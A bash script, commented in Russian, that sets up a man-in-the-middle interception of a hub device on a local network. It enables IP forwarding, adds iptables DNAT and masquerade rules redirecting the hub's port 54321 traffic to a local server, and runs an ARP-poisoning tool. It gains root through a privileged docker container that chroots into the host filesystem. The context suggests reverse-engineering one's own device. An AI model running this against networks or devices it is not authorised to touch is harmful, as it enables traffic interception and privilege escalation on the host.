#!/usr/bin/env bash
# Поднять временный MITM-перехват хаба (ARP poison + DNAT на локальный сервер).
# Root-команды выполняются через привилегированный docker-контейнер
# (пользователь в группе docker).
#
# Обязательные переменные окружения (значения этой сети в репозиторий не входят):
#   IFACE (по умолчанию wlan0), HUB_IP, HUB_MAC, OUR_IP, OUR_MAC,
#   GW_IP, GW_MAC
# Необязательные: LOCAL_PORT (15433), TARGET_IP (OUR_IP), TARGET_PORT (LOCAL_PORT)
set -euo pipefail

PROJECT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
IFACE="${IFACE:-wlan0}"
: "${HUB_IP:?задайте HUB_IP}"
: "${HUB_MAC:?задайте HUB_MAC}"
: "${OUR_IP:?задайте OUR_IP}"
: "${OUR_MAC:?задайте OUR_MAC}"
: "${GW_IP:?задайте GW_IP}"
: "${GW_MAC:?задайте GW_MAC}"
LOCAL_PORT="${LOCAL_PORT:-15433}"
TARGET_IP="${TARGET_IP:-$OUR_IP}"
TARGET_PORT="${TARGET_PORT:-$LOCAL_PORT}"
IMAGE="${IMAGE:-moby/buildkit:buildx-stable-1}"
CHROOT=(docker run --rm --privileged --net=host --pid=host -v /:/host
        --entrypoint /usr/sbin/chroot "$IMAGE" /host)

echo "[mitm] sysctl..."
docker run --rm --privileged --net=host --entrypoint /sbin/sysctl "$IMAGE" -q \
  -w net.ipv4.ip_forward=1 \
     net.ipv4.conf.all.send_redirects=0 \
     "net.ipv4.conf.${IFACE}.send_redirects=0" >/dev/null

echo "[mitm] iptables..."
# убрать возможные старые правила
while "${CHROOT[@]}" iptables -D FORWARD -s "$HUB_IP" -j ACCEPT 2>/dev/null; do :; done
while "${CHROOT[@]}" iptables -D FORWARD -d "$HUB_IP" -j ACCEPT 2>/dev/null; do :; done
while "${CHROOT[@]}" iptables -t nat -D POSTROUTING -s "$HUB_IP" -o "$IFACE" -j MASQUERADE 2>/dev/null; do :; done
while "${CHROOT[@]}" iptables -t nat -D PREROUTING -s "$HUB_IP" -p tcp --dport 54321 -j DNAT --to-destination "${TARGET_IP}:${TARGET_PORT}" 2>/dev/null; do :; done

"${CHROOT[@]}" iptables -I FORWARD 1 -s "$HUB_IP" -j ACCEPT
"${CHROOT[@]}" iptables -I FORWARD 1 -d "$HUB_IP" -j ACCEPT
"${CHROOT[@]}" iptables -t nat -I POSTROUTING 1 -s "$HUB_IP" -o "$IFACE" -j MASQUERADE
"${CHROOT[@]}" iptables -t nat -I PREROUTING 1 -s "$HUB_IP" -p tcp --dport 54321 \
  -j DNAT --to-destination "${TARGET_IP}:${TARGET_PORT}"

echo "[mitm] ARP poison..."
docker rm -f cleverhub-arp-poison >/dev/null 2>&1 || true
docker run -d --name cleverhub-arp-poison --privileged --net=host --pid=host \
  -v /:/host --entrypoint /usr/sbin/chroot "$IMAGE" /host \
  /usr/bin/python3 "$PROJECT_DIR/tools/arp_poison_hub.py" \
  --iface "$IFACE" --our-mac "$OUR_MAC" \
  --hub-ip "$HUB_IP" --hub-mac "$HUB_MAC" \
  --gw-ip "$GW_IP" --gw-mac "$GW_MAC" >/dev/null
echo "[mitm] up: hub ${HUB_IP} -> ${TARGET_IP}:${TARGET_PORT} (iface ${IFACE})"
